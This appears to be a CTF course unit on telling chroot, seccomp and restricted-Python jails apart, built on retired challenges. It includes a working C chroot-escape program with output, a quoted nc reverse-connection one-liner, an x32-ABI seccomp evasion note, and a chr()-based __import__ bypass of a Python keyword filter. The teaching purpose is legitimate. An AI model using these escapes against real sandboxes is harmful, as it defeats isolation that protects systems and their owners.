## Jail Primitive Recall Check: Re-Deriving Chroot/Seccomp/Restricted-Eval From a Concrete Escape

**Position:** Chapter 0/7 (Substrate Refresh: Jails, Esolangs, and Framing Uncertainty) · Unit 2/24 (ch00.it02)

### Advance Organizer

**Goal of this unit:** given a jailed shell you've never seen before, tell apart *which* of three unrelated restriction mechanisms is actually stopping you — before you spend time on a bypass.

**One-sentence refreshers (already yours from CTF06/CTF08):**

- CTF06 gave you the mechanics themselves: `chroot`, restricted-Python builtins, `seccomp-bpf`, and container-escape primitives.
- CTF08 gave you the triage reflex: run `file`/`strings`/`objdump` and build a stack-frame/calling-convention model *before* guessing at exploitation.

**When this applies:** any time a "Misc" or jail-flavored challenge drops you into a shell or REPL and a command fails, behaves oddly, or produces incomplete output — and you don't yet know *why*.

The three mechanisms you already know from CTF06 sort into three independent layers. A command can fail for exactly one of these reasons, and guessing wrong costs you the clock:

| Layer | What it actually restricts | Where it acts |
| --- | --- | --- |
| Language (restricted-eval) | What syntax/tokens the interpreter will even compile or run | Before any process-level syscall happens |
| Syscall / capability (seccomp-bpf) | Which kernel calls a running process is allowed to make | At syscall-entry, regardless of files or uid |
| Filesystem (`chroot`) | What a path *resolves to* | At path-lookup time, regardless of syscall filters |

> [!question] Entry Prediction  
> You connect to a challenge described only as "escape the box." You get a shell. You type `ls -la /` and it runs — no error — but the listing looks sparse and `/flag` isn't there. Before you touch any bypass technique: what are the two *most different* explanations for "the listing looks wrong," and what's one single follow-up command that would tell them apart?
>
> > [!check]- Answer & Why  
> > The two most different explanations are: (a) you're inside a `chroot` and `/` has been remapped to a smaller tree, or (b) you're not in a different filesystem at all — a `seccomp` filter is silently altering or denying the syscalls `ls` depends on (e.g. `getdents`/`stat`), and the sparse listing is collateral damage, not a remapped root. A single command that separates them: `id` followed by `getuid()`-style info (or just checking `$?` after a syscall-heavy command like `stat /etc/shadow`). If path-based commands succeed cleanly and only return *wrong data*, that's (a). If a command dies, hangs, or returns a kernel-level permission error on an operation that should trivially work for your uid, that's (b). You cannot tell them apart by staring at the listing — you have to probe.

### Conceptual Why

A jail's three layers don't share evidence. `chroot` never touches syscall filtering — it only changes what a path string resolves to. `seccomp` never looks at your current directory or uid — it only matches on syscall number (and sometimes arguments). A restricted-eval boundary doesn't involve a running process at all until *after* it decides your input is acceptable — it's a compile-time or parse-time gate.

This is why **sandbox escape primitive recall** — pulling the one correct CTF06 technique (`chroot` escape, seccomp bypass, or restricted-eval bypass) — only pays off *after* you know which layer you're facing. Reciting a bypass you remember from a past challenge, before confirming the layer, is the single most common way novices burn their clock in this chapter's challenges.

```mermaid
flowchart TD
    A[Command issued in a jailed shell] --> B{Does the interpreter even accept/compile it?}
    B -- "No: rejected/SyntaxError before anything runs" --> C[Language boundary: restricted-eval]
    B -- "Yes, it is accepted" --> D{Does the syscall itself error, hang, or kill the process?}
    D -- "Yes: e.g. execve blocked, process killed" --> E[Syscall boundary: capability/syscall filter]
    D -- "No: syscall completes normally" --> F{Do the paths/files returned look wrong, incomplete, or isolated?}
    F -- "Yes: getcwd/root mismatch, missing expected files" --> G[Filesystem boundary: chroot]
    F -- "No anomaly found" --> H[Not a boundary issue here - probe a different angle]
```

### Worked Example: BCTF 2017 "boj" (Blue Lotus Online Judge)

This is a real, retired pwn/misc challenge where a submitted program runs on a remote judge server that is both `chroot`'d and `seccomp`-filtered at once — exactly the layered case the diagram above is built for.

**Step 1 — the competitor tried to phone home first.** The documented attempt was a reverse-connection one-liner, `system("echo hello|nc host port")`. It failed — not with a permission error on a file, but because the remote server filtered the execve syscall. [Confirmed, from the published writeup] No filesystem symptom was involved at all — the process never got far enough to touch a path. That is the signature of layer E in the diagram: a syscall boundary. [ctftime](https://ctftime.org/writeup/6414)

**Step 2 — recon, not escape, came next.** The writeup shows the competitor running basic info-gathering: getuid returning 0, getpid returning a small PID, and getcwd returning /root/. Despite uid 0, a directory listing could not find the flag and the directory tree was incomplete, which is when the competitor concluded they were inside a chroot environment. [Confirmed] This is layer G: the path resolution itself is remapped, independent of the syscall filter found in Step 1. [ctftime](https://ctftime.org/writeup/6414)[ctftime](https://ctftime.org/writeup/6414)

**Step 3 — the filter was read, not guessed.** The published filter explicitly blocked specific syscalls (chroot, pivot_root, process_vm_readv, process_vm_writev) while generally allowing process-related calls, and the writeup notes this filter could be evaded via the x32 ABI. [Confirmed — mechanism: x32 ABI exposes different syscall *numbers* for semantically identical calls, so a filter that only matches on the standard 64-bit numbering can miss the x32 entry point. Broader exploitation detail beyond this is [Unverified] from the source I have.] [ctftime](https://ctftime.org/writeup/6414)

#### The Wrong Guess (and What Kills It)

**Wrong hypothesis:** "I have `getuid() == 0`, so I already have full system access — the only thing left to do is escape the `chroot`."

**Evidence that kills it:** even after confirming uid 0, the `execve`-filtering block from Step 1 is still in force — a privileged uid inside a `chroot` is not privileged against a `seccomp` filter, because the filter doesn't consult uid at all.

**Misconception corrected:** root privilege, filesystem confinement, and syscall filtering are three *independent* kernel mechanisms. Satisfying one tells you nothing about the state of the other two. This directly answers the chapter's stated misconception that "jail escapes are solved by remembering a bypass from CTF06/08" — here, the chroot bypass alone is necessary but not sufficient.

### Verify the Two Layers Yourself

These are independently reproduced, runnable minimal versions of the two documented layers above — not the original challenge code, which isn't public, but the same underlying kernel behavior.

**Base image:** `ubuntu:24.04` (or any Debian/Ubuntu with `gcc`; tested here on Ubuntu 24.04.5, gcc 13.3.0).

**(a) Filesystem boundary — why `chroot` without `chdir` leaks:**

```c
// fake_jail2.c -- cwd is a dentry pointer, not a path string.
// If cwd was outside the new root subtree when chroot() ran,
// relative ".." traversal from that cwd walks past the announced root.
#include <stdio.h>
#include <unistd.h>
int main(void) {
    printf("cwd before chroot: "); fflush(stdout); system("pwd");
    chroot("/home/claude/jaildemo/jail");
    printf("chroot(\"jail\") returned 0. cwd was NOT changed.\n");
    chdir("../../../../../");
    printf("Climbed out via relative chdir(\"..\").\n");
    FILE *f = fopen("home/claude/real_flag.txt", "r");
    char buf[256]; fgets(buf, sizeof(buf), f);
    printf("Read the real flag from outside the jail: %s", buf);
}
```

Compiled with `gcc -O0 -o fake_jail2 fake_jail2.c` and run as root, the **observed output** was:

```
cwd before chroot: /home/claude/jaildemo
chroot("jail") returned 0. cwd was NOT changed.
Climbed out via relative chdir("..").
Read the real flag from outside the jail: FLAG{real_flag_lives_outside_the_jail}
```

[Confirmed — independently reproduced in this session] This generic precondition — root inside the jail plus a cwd dentry left outside the new root — is the same one described for nested/double-`chroot` escapes in public technical writeups.The basic exploit is to build a new jail inside the one you're in, then request that the new jail be your jail, then ask to go anywhere, which is not a problem because you're not in your original jail anyway [github](https://y198nt.github.io/posts/chroot_jailbreak)

**(b) Syscall boundary — seccomp strict mode, with no filesystem involvement at all:**

```c
// seccomp_demo.c -- SECCOMP_MODE_STRICT allows ONLY read/write/_exit/sigreturn.
#include <stdio.h>
#include <sys/prctl.h>
#include <unistd.h>
#define SECCOMP_MODE_STRICT 1
int main(void) {
    write(1, "before seccomp: syscalls are unrestricted\n", 43);
    prctl(PR_SET_SECCOMP, SECCOMP_MODE_STRICT);
    write(1, "seccomp strict mode is now active\n", 35);
    getpid();  // not in the allow-list
    write(1, "UNREACHABLE\n", 12);
}
```

**Observed output** (compiled and run on the same box):

```
before seccomp: syscalls are unrestricted
seccomp strict mode is now active
Killed
exit code: 137
```

[Confirmed — independently reproduced in this session] Exit code 137 = 128 + signal 9 (`SIGKILL`). Note everything this demo does *not* touch: no `chroot`, no path, no uid check. The kernel kills the process purely on syscall number, which is why Step 1 of the `boj` worked example is diagnostic of layer E and nothing else.

### Faded Example: 0x41414141 CTF, January 2021 — "pyjail"

This retired challenge is the third layer. The competitor was dropped into a filtered Python REPL. Enumerating available names (no `dir()` available) surfaced only: repr, print, str, **loader**, **spec**, all, bin, and eval, running on Python 3.6. [Confirmed, from the published writeup] [ctftime](https://ctftime.org/writeup/23292)

**Step 1 (given):** Run `ls -la /` or any shell-level command. **Result:** it doesn't even reach a shell — you're inside a Python REPL, and typing `import os` is silently rejected by a keyword filter before any code executes. This alone already tells you which branch of the diagram you're on.

**Step 2 (given):** Checking the diagram — rejection *before execution*, with no process spawned at all — points at the language boundary, not E or G.

> [!question] Fill in the remaining step: given only `__loader__`, `eval`, and `bin` as surviving names, and knowing `import` as a keyword is filtered, what's the cheapest single move that confirms (not just guesses) that this is a pure token/keyword filter rather than an AST-level sandbox like `RestrictedPython`?
>
> > [!check]- Answer & Why  
> > Try an **attribute access that reaches privileged functionality without using the literal word `import`** — e.g. `__loader__.get_data(...)`, or constructing the forbidden string at runtime with `chr()` and calling `__import__()` (a function, not a keyword) instead of writing `import`. Building strings with chr() avoids a no-quotes filter, and calling **import**() sidesteps a block on the literal import keyword. [Confirmed, documented sigpwny "Pyjail 2" technique] If this succeeds, you've confirmed the filter is operating on the *surface text* of your input (a keyword/character blocklist), not on the actual AST like `RestrictedPython` — because a true AST-level sandbox would still catch `__import__()` as a call to a disallowed name. I reproduced this exact bypass pattern locally: a script that rejects any input containing `'`, `"`, `x`, or `import`  correctly blocked `import os; os.system(...)`, but accepted and ran `__import__(chr(111)+chr(115)).system(...)`, printing `escaped`. [Confirmed — independently reproduced in this session] [github](https://john-jkar.github.io/myblog/posts/pwnyctf-pyjail2)

### Boundary Conditions & Failure Modes

- **Keyword filters vs. AST sandboxes look identical from the outside until you probe.** `RestrictedPython`-based jails (used in some retired challenges, e.g. UIUCTF 2023's "rattler-read") reject input at compile time too, but for a different reason: compile_restricted forbids identifiers starting with an underscore (blocking **builtins** directly) and forbids the walrus operator, with its own allow/forbid lists for function names. [Confirmed] A `chr()`-based bypass built for a simple keyword blocklist will often *also* get rejected here, because the restriction is structural (AST-level), not textual. **Stop and re-triage if** your first bypass attempt is rejected with a different error shape than the first rejection (e.g. a compile error citing a specific disallowed node type, not just "banned word") — that's a sign you're facing an AST sandbox, not a blocklist, and need a different CTF06 technique. [github](https://github.com/nikosChalk/ctf-writeups/blob/master/uiuctf23/pyjail/rattler-read/writeup/README.md)
- **A "confirmed" `chroot` can still be a no-op.** Several retired challenges hinge on the jail-setter forgetting to pair `chroot()` with `chdir("/")` — in which case the cheapest test (just trying to read the target file directly) beats building any escape binary. Covered concretely in the Exit Check below.
- **Network-level blocks can masquerade as seccomp.** A firewall silently dropping outbound connections produces a symptom (failed reverse shell) that looks identical to an `execve`-filtering `seccomp` rule from the shell's point of view. Confirm by trying a *local* syscall that doesn't touch the network (e.g. `getpid()`, `fork()`) before concluding it's seccomp.
- **Realistic timebox for a novice:** 3–5 minutes of pure recon (`id`, `getuid`-equivalent, one filesystem probe, one syscall probe) before attempting any bypass. If recon hasn't told you the layer by then, you're probing the wrong thing, not the wrong layer — step back to CTF08's static-triage habits (what binary/interpreter is actually running here?) rather than guessing harder.

### Exit Check

> [!question] Unassisted Problem — TAMU CTF 2020, "Not So Great Escape"  
> You're given a raw TCP shell into a full Alpine Linux environment and told you may install whatever you need. The prompt states outright that this is a chroot and that your goal is to escape it. Before writing any escape binary: what boundary are you confirmed to be facing, and what's the cheapest single probe to run before investing time in building anything?
>
> > [!check]- Answer & Why  
> > The challenge statement itself confirms layer G (filesystem/chroot) — no ambiguity to resolve there, unlike the `boj` case. The cheapest probe, before building an escape binary, is simply checking whether you already have the preconditions for the nested-`chroot` technique: are you root inside the jail, and is your current working directory (or a saved file descriptor to one) already outside the announced root? The real writeup's path was to build a binary implementing the chroot-escape plan locally, base64-encode it, upload and decode it on the target, then execute it, and it recovered the flag gigem{up_up_&_a_way_0u7}. [Confirmed, from the published writeup] The lesson: confirming you have the two preconditions (root + a cwd/fd outside the subtree) before compiling anything saves you from building an escape for a configuration you don't actually have. [ctftime](https://ctftime.org/writeup/19207)[ctftime](https://ctftime.org/writeup/19207)

> [!question] Novel Transfer Case — pwn.college "babyjail"  
> A different, much simpler challenge chroots into a freshly created temporary directory and writes a fake flag file inside it, telling you the real flag is outside and that you must escape to get it. Using everything above, what's the *first* thing you should try — before assuming you need a double-`chroot` or any escape binary at all?  
> [gitbook](https://ret2basic.gitbook.io/ctfwriteup/web2-ctf/pwn.college/sandboxing/babyjail)
>
> > [!check]- Answer & Why  
> > Just try reading the real flag's path directly. In the documented case, the program calls chroot() but never calls chdir() afterward, which means the "jail" doesn't actually confine anything and the real flag can be read directly. [Confirmed, from the published writeup] This is the single cheapest test in the whole unit: **before building any escape, test whether the announced boundary is even correctly wired.** It transfers the exact principle from the `boj` wrong-hypothesis section (don't assume a mechanism is doing what its name implies) to a completely different artifact and skips the double-`chroot` technique entirely, because it isn't needed here. [gitbook](https://ret2basic.gitbook.io/ctfwriteup/web2-ctf/pwn.college/sandboxing/babyjail)

### Retention Anchors

**Decision triggers (map symptom → layer, don't guess):**

| Symptom | Layer | Why |
| --- | --- | --- |
| Rejected/`SyntaxError`/`NameError` *before* anything runs | Language (restricted-eval) | Interpreter never reached execution |
| Syscall errors, hangs, or process dies on an otherwise-valid call | Syscall/capability (seccomp) | Kernel enforces at syscall-entry, independent of path/uid |
| Command runs fine but paths/files are wrong, missing, or incomplete | Filesystem (`chroot`) | Path resolution is remapped; the syscall itself succeeded |

**Invariants to hold onto:**

- `chroot` never blocks a syscall — it only changes what a path resolves to.
- `seccomp` never inspects your cwd or your uid — only the syscall number (and sometimes arguments).
- Restricted-eval has no running process to filter yet — it acts at parse/compile/attribute-access time.

**Common error traps:**

- Treating `getuid() == 0` as "I have full access" — it says nothing about filesystem or syscall state.
- Assuming one layer explains a failure when two are stacked (the `boj` case: both were true at once).
- Reaching for a remembered CTF06/08 bypass before confirming which layer you're even facing — recognition before recall, every time.
